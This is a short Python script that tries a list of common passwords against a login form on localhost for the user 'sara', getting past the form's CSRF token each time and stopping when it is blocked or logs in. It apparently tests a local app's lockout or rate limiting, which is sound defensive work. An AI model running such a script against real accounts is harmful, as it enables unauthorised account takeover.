import re
import urllib.request
import urllib.parse
import urllib.error
import http.cookiejar

URL = "http://127.0.0.1:5001/login"
GUESSES = ["123456", "password", "qwerty", "letmein", "sara2026", "welcome1",
           "football", "monkey123", "sunshine", "iloveyou", "password1", "green-tiger-lake"]

jar = http.cookiejar.CookieJar()
browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

for number, guess in enumerate(GUESSES, start=1):
    page = browser.open(URL).read().decode()
    token = re.search('name="csrf_token" value="(.*?)"', page).group(1)
    data = urllib.parse.urlencode({"csrf_token": token, "username": "sara", "password": guess}).encode()
    try:
        answer = browser.open(URL, data).read().decode()
    except urllib.error.HTTPError as e:
        print(number, guess, "->", e.code, "blocked")
        break
    if "Wrong username or password" in answer:
        print(number, guess, "-> wrong")
    else:
        print(number, guess, "-> LOGGED IN, password found!")
        break
